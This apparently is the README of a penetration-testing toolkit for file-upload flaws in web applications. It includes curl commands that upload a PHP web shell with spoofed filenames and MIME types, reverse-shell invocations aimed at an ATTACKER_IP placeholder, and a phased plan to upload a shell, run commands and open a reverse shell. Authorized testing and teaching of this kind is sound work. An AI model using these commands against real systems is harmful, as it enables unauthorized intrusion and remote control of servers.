# 🔒 File Upload Vulnerability Assessment Framework

A comprehensive Linux-based security testing framework for assessing file upload vulnerabilities in web applications. This professional toolkit includes automated testing scripts, various bypass payloads, polyglot files, and detailed reporting templates.

![Version](https://img.shields.io/badge/version-1.0-blue)
![Python](https://img.shields.io/badge/python-3.8+-green)
![License](https://img.shields.io/badge/license-Educational-yellow)
![Platform](https://img.shields.io/badge/platform-Linux-orange)

---

## ⚠️ Legal Disclaimer

**FOR AUTHORIZED SECURITY TESTING ONLY**

This toolkit is designed for legitimate security research and authorized penetration testing. Unauthorized use against systems you don't own or have explicit permission to test is **ILLEGAL** and unethical.

- ✅ Use only with written authorization
- ✅ Follow responsible disclosure practices
- ✅ Respect scope boundaries
- ❌ Never use on production systems without permission
- ❌ Never access or exfiltrate sensitive data unnecessarily

**You are responsible for complying with all applicable laws.**

---

## 📋 Table of Contents

- [Features](#features)
- [Project Structure](#project-structure)
- [Quick Start](#quick-start)
- [Installation](#installation)
- [Usage](#usage)
  - [Automated Testing](#automated-testing)
  - [Interactive Testing](#interactive-testing)
  - [Manual Testing](#manual-testing)
- [Payloads](#payloads)
- [Documentation](#documentation)
- [Testing Workflow](#testing-workflow)
- [Reporting](#reporting)
- [Troubleshooting](#troubleshooting)
- [Contributing](#contributing)

---

## ✨ Features

### 🎯 Comprehensive Testing
- **8+ Bypass Techniques**: Extension manipulation, MIME spoofing, polyglots, null byte injection
- **Automated Testing**: Python-based automated test suite with JSON results
- **Interactive Mode**: Manual testing with guided menu interface
- **Batch Testing**: Test multiple payloads and techniques in sequence

### 💣 Advanced Payloads
- **Web Shells**: PHP, JSP, and ASPX shells with GUI interfaces
- **Polyglot Files**: Image-script hybrids (GIF+PHP, JPEG+PHP, PNG+PHP)
- **Reverse Shells**: Python, Bash, and one-liner collections
- **Bypass Variants**: Double extension, case manipulation, alternative extensions

### 📊 Professional Reporting
- **Detailed Reports**: Markdown-based vulnerability reports
- **Testing Checklists**: Comprehensive testing methodology
- **Risk Analysis**: CVSS scoring and business impact assessment
- **Evidence Management**: Screenshot organization and metadata tracking

### 🛠️ Developer-Friendly
- **Well-Documented**: Extensive documentation and usage guides
- **Modular Design**: Easy to extend and customize
- **Cross-Platform**: Works on Linux, macOS, and Windows (WSL/Git Bash)
- **No External Dependencies**: Minimal requirements (Python + requests)

---

## 📁 Project Structure

```
File Upload Vulnerability Assessment/
│
├── 📂 payloads/                    # Attack payloads
│   ├── webshells/                  # Web shell payloads
│   │   ├── php/                    # PHP shells
│   │   │   ├── simple_shell.php    # Basic command shell
│   │   │   ├── advanced_shell.php  # Full-featured GUI shell
│   │   │   ├── shell.php.jpg       # Double extension bypass
│   │   │   ├── shell.phtml         # Alternative extension
│   │   │   └── shell_nullbyte.php%00.jpg
│   │   ├── jsp/                    # Java Server Pages shells
│   │   └── aspx/                   # ASP.NET shells
│   ├── polyglots/                  # Polyglot files
│   │   ├── gif_php_polyglot.php    # GIF + PHP
│   │   ├── jpeg_php_polyglot.php   # JPEG + PHP
│   │   ├── png_php_polyglot.php    # PNG + PHP
│   │   └── polyglot_generator.py   # Generate custom polyglots
│   └── reverse_shells/             # Reverse shell payloads
│       ├── reverse_shell.py        # Python reverse shell
│       ├── reverse_shell.sh        # Bash reverse shell
│       └── oneliners.txt           # One-liner collection
│
├── 📂 tests/                       # Testing tools
│   ├── upload_tests.py             # Automated testing suite
│   ├── interactive_tester.py       # Interactive testing mode
│   └── requirements.txt            # Python dependencies
│
├── 📂 scripts/                     # Automation scripts
│   ├── test_runner.sh              # Main test runner
│   └── setup.sh                    # Quick setup script
│
├── 📂 docs/                        # Documentation
│   ├── bypass_techniques.md        # Bypass techniques guide
│   ├── usage_guide.md              # Complete usage guide
│   └── risk_analysis.md            # Risk assessment guide
│
├── 📂 reports/                     # Reporting templates
│   └── templates/
│       ├── vulnerability_report_template.md
│       └── testing_checklist.md
│
├── 📂 results/                     # Test results
│   ├── test_results_*.json         # Automated test results
│   └── screenshots/                # Evidence screenshots
│
└── 📄 README.md                    # This file
```

---

## 🚀 Quick Start

### 1️⃣ Clone or Download the Project

```bash
cd "File Upload Vulnerability Assessment"
```

### 2️⃣ Run Setup Script

```bash
cd scripts
bash setup.sh
```

### 3️⃣ Run Your First Test

```bash
# Automated testing
bash test_runner.sh -u http://target.com/upload.php -t auto

# OR interactive testing
cd ../tests
python3 interactive_tester.py
```

---

## 💻 Installation

### Prerequisites

- **Operating System**: Linux, macOS, or Windows (WSL/Git Bash)
- **Python**: 3.8 or higher
- **pip**: Python package manager

### Manual Installation

1. **Install Python dependencies**:

```bash
cd tests
pip install -r requirements.txt
```

2. **Make scripts executable** (Linux/Mac):

```bash
chmod +x scripts/*.sh
chmod +x payloads/reverse_shells/*.sh
```

3. **Verify installation**:

```bash
python3 tests/upload_tests.py --help
```

---

## 📖 Usage

### Automated Testing

The automated testing suite runs multiple bypass techniques against a target.

**Basic Usage**:
```bash
cd tests
python3 upload_tests.py -u http://target.com/upload.php \
                        -f ../payloads/webshells/php/simple_shell.php
```

**With Polyglot Testing**:
```bash
python3 upload_tests.py -u http://target.com/upload.php \
                        -f ../payloads/webshells/php/simple_shell.php \
                        -p ../payloads/polyglots/gif_php_polyglot.php
```

**Custom Parameters**:
```bash
python3 upload_tests.py -u http://target.com/upload.php \
                        -f ../payloads/webshells/php/simple_shell.php \
                        --param upload_file \
                        -o /path/to/results
```

**Tests Performed**:
- ✅ Direct upload with original extension
- ✅ Double extension bypass (.php.jpg)
- ✅ Case manipulation (.PHP, .PhP)
- ✅ Alternative extensions (.phtml, .php5)
- ✅ Null byte injection (.php%00.jpg)
- ✅ MIME type bypass
- ✅ Polyglot file upload
- ✅ .htaccess upload

### Interactive Testing

For manual control and exploration:

```bash
cd tests
python3 interactive_tester.py
```

Follow the prompts to:
1. Enter target URL
2. Select payload file
3. Choose specific tests to run
4. View real-time results

### Using the Test Runner Script

The test runner provides an all-in-one interface:

```bash
cd scripts

# Run all automated tests
./test_runner.sh -u http://target.com/upload.php -t auto

# Test polyglot files
./test_runner.sh -u http://target.com/upload.php -t polyglot

# Interactive mode
./test_runner.sh -u http://target.com/upload.php -t manual

# Run everything
./test_runner.sh -u http://target.com/upload.php -t all
```

### Manual Testing with cURL

```bash
# Direct upload
curl -X POST -F "file=@payloads/webshells/php/simple_shell.php" \
     http://target.com/upload.php

# With custom filename
curl -X POST -F "file=@payloads/webshells/php/simple_shell.php;filename=shell.php.jpg" \
     http://target.com/upload.php

# With MIME type spoofing
curl -X POST -F "file=@payloads/webshells/php/simple_shell.php;type=image/jpeg" \
     http://target.com/upload.php
```

---

## 💣 Payloads

### Web Shells

#### PHP Shells

**1. Simple Shell** (`simple_shell.php`)
- Basic command execution
- Clean, minimal design
- Usage: `?cmd=whoami`

**2. Advanced Shell** (`advanced_shell.php`)
- Full-featured GUI interface
- Command execution panel
- File upload capability
- System information display
- Reverse shell generator
- Usage: Access via browser

**3. Bypass Variants**
- `shell.php.jpg` - Double extension
- `shell.phtml` - Alternative extension
- `shell_nullbyte.php%00.jpg` - Null byte injection

#### JSP Shell (`shell.jsp`)
- For Java web applications
- Tomcat, JBoss, WebLogic compatible

#### ASPX Shell (`shell.aspx`)
- For ASP.NET applications
- IIS compatible

### Polyglot Files

Files that appear as valid images but contain executable code:

```bash
cd payloads/polyglots

# Generate custom polyglots
python3 polyglot_generator.py

# Generated files:
# - shell.gif.php (GIF + PHP)
# - shell.jpg.php (JPEG + PHP)
# - shell.png.php (PNG + PHP)
```

### Reverse Shells

**Python Reverse Shell**:
```bash
python3 payloads/reverse_shells/reverse_shell.py <ATTACKER_IP> <PORT>
```

**Bash Reverse Shell**:
```bash
bash payloads/reverse_shells/reverse_shell.sh <ATTACKER_IP> <PORT>
```

**One-liners**: See `payloads/reverse_shells/oneliners.txt` for various languages.

---

## 📚 Documentation

Comprehensive documentation is available in the `docs/` directory:

### [Bypass Techniques Guide](docs/bypass_techniques.md)
- Extension-based bypasses
- MIME type manipulation
- Polyglot file creation
- Path manipulation
- Server configuration exploitation
- Defense-in-depth strategies

### [Usage Guide](docs/usage_guide.md)
- Detailed installation instructions
- Testing methodology
- Payload descriptions
- Exploitation techniques
- Report generation
- Troubleshooting

### [Risk Analysis](docs/risk_analysis.md)
- CVSS scoring methodology
- Business impact assessment
- Industry-specific risks
- Compliance implications
- Real-world case studies

---

## 🔄 Testing Workflow

### Phase 1: Reconnaissance
1. Identify file upload functionality
2. Analyze client-side validation
3. Document upload parameters
4. Check file size limits

### Phase 2: Automated Testing
```bash
cd scripts
./test_runner.sh -u http://target.com/upload.php -t all
```

### Phase 3: Manual Verification
1. Review automated test results
2. Verify successful uploads
3. Test code execution
4. Document findings

### Phase 4: Exploitation
1. Upload functional web shell
2. Access uploaded file
3. Execute commands
4. Establish reverse shell (if needed)

### Phase 5: Evidence Collection
1. Capture screenshots
2. Save HTTP requests/responses
3. Document command output
4. Record file locations

### Phase 6: Reporting
1. Use report template
2. Include evidence
3. Assess risk and impact
4. Provide remediation steps

---

## 📝 Reporting

### Generate Report

1. **Copy Template**:
```bash
cp reports/templates/vulnerability_report_template.md \
   reports/my_assessment_report.md
```

2. **Fill in Details**:
- Client information
- Vulnerability details
- Proof of concept
- Screenshots
- Impact assessment
- Remediation recommendations

3. **Use Checklist**:
```bash
cp reports/templates/testing_checklist.md \
   reports/my_testing_checklist.md
```

### Evidence Management

**Screenshot Organization**:
```
results/screenshots/
├── 01_upload_form.png
├── 02_upload_request.png
├── 03_successful_upload.png
├── 04_file_location.png
├── 05_code_execution.png
└── 06_system_info.png
```

**Test Results**:
- JSON results: `results/test_results_YYYYMMDD_HHMMSS.json`
- Parsed automatically by test runner
- Import into security tools or databases

---

## 🔧 Troubleshooting

### Common Issues

#### Issue: "Python module not found"
```bash
# Solution: Install dependencies
cd tests
pip3 install -r requirements.txt
```

#### Issue: "Permission denied" on scripts
```bash
# Solution: Make scripts executable
chmod +x scripts/*.sh
```

#### Issue: "Upload rejected - all techniques fail"
```bash
# Possible causes:
# 1. Strong validation in place (good security!)
# 2. WAF blocking requests
# 3. Authentication required
# 4. IP blocked

# Try:
# - Review application source if available
# - Test from different IP
# - Check for WAF signatures
# - Use Burp Suite for detailed analysis
```

#### Issue: "File uploaded but not accessible"
```bash
# Try different paths:
http://target.com/uploads/filename
http://target.com/files/filename
http://target.com/upload/filename
http://target.com/media/filename

# Check for:
# - Random filename generation
# - Files moved to different location
# - Download-only access
```

### Getting Help

1. **Read Documentation**: Check `docs/usage_guide.md`
2. **Review Examples**: See test output for guidance
3. **Check Logs**: Review test results JSON files
4. **Test Locally**: Set up test environment first

---

## 🎓 Learning Resources

### Recommended Reading
- OWASP File Upload Cheat Sheet
- PortSwigger Web Security Academy - File Upload Vulnerabilities
- OWASP Testing Guide - Testing for File Upload
- CWE-434: Unrestricted Upload of File with Dangerous Type

### Practice Platforms
- DVWA (Damn Vulnerable Web Application)
- WebGoat
- HackTheBox
- TryHackMe
- PentesterLab

### Related Tools
- Burp Suite - HTTP interceptor and modifier
- OWASP ZAP - Security scanner
- Nikto - Web server scanner
- Gobuster - Directory/file brute forcing

---

## 🛡️ Security Best Practices

### For Testers

1. **Always Get Authorization**: Written permission is mandatory
2. **Respect Scope**: Stay within defined boundaries
3. **Avoid Damage**: Don't delete files or disrupt services
4. **Protect Data**: Don't access sensitive data unnecessarily
5. **Clean Up**: Remove uploaded files after testing
6. **Report Responsibly**: Follow disclosure guidelines

### For Developers

1. **Whitelist Validation**: Only allow specific file types
2. **Content Inspection**: Validate actual file content
3. **Secure Storage**: Store files outside webroot
4. **Random Filenames**: Don't use user-supplied names
5. **Access Controls**: Require authentication
6. **Security Headers**: Set proper Content-Type and CSP
7. **Regular Testing**: Conduct security assessments
8. **Keep Updated**: Apply security patches promptly

---

## 📊 Project Statistics

- **Payloads**: 15+ ready-to-use payloads
- **Test Cases**: 8 automated bypass techniques
- **Documentation**: 3 comprehensive guides (50+ pages)
- **Report Templates**: 2 professional templates
- **Supported Languages**: PHP, JSP, ASPX, Python, Bash
- **Testing Modes**: Automated, Interactive, Manual

---

## 🤝 Contributing

Contributions are welcome! Here's how you can help:

### Adding New Payloads
1. Create payload in appropriate directory
2. Document bypass technique used
3. Test thoroughly
4. Add usage instructions

### Improving Documentation
1. Fix typos or unclear instructions
2. Add examples
3. Expand troubleshooting section
4. Share real-world experiences (responsibly)

### Reporting Issues
1. Describe the problem clearly
2. Include steps to reproduce
3. Provide environment details
4. Suggest potential solutions

---

## 📜 License

This project is released for **educational and authorized security testing purposes only**.

**Terms of Use**:
- ✅ Authorized security testing
- ✅ Educational research
- ✅ Security training
- ❌ Unauthorized access
- ❌ Malicious use
- ❌ Illegal activities

**By using this toolkit, you agree to use it responsibly and legally.**

---

## 👥 Credits

### Developed By
Security Testing Team

### Inspired By
- OWASP Security Testing Guide
- PortSwigger Research
- Bug Bounty Community
- Offensive Security Training

### Special Thanks
- OWASP Community
- Security researchers worldwide
- Open source security tools

---

## 📞 Contact & Support

**For Security Issues**: Report responsibly to application owners  
**For Tool Issues**: Review documentation and troubleshooting guide  
**For Learning**: Check recommended resources section

---

## 🔄 Version History

### v1.0 (January 2026)
- Initial release
- 15+ payloads (PHP, JSP, ASPX)
- Automated testing suite
- Interactive testing mode
- Comprehensive documentation
- Professional report templates
- Bash automation scripts

---

## ⚖️ Final Legal Notice

**READ CAREFULLY**

This toolkit is provided "AS IS" for educational purposes. The creators and contributors:
- Make no warranties about completeness or accuracy
- Are not responsible for misuse or damages
- Assume no liability for illegal use
- Strongly advocate for responsible disclosure

**You are solely responsible for your actions.**

Unauthorized computer access is illegal under:
- Computer Fraud and Abuse Act (CFAA) - USA
- Computer Misuse Act - UK
- Similar laws in other jurisdictions

**Always obtain written permission before testing.**

---

## 🎯 Summary

This framework provides everything needed for professional file upload vulnerability assessment:

✅ **Comprehensive Testing**: Automated and manual testing modes  
✅ **Diverse Payloads**: Web shells, polyglots, reverse shells  
✅ **Professional Reports**: Templates and evidence management  
✅ **Educational**: Detailed documentation and learning resources  
✅ **Real-World Focus**: Practical techniques and remediation guidance

**Use responsibly. Test ethically. Report professionally.**

---

Made with 🔒 by Security Researchers, for Security Researchers

*Stay legal. Stay ethical. Stay secure.*
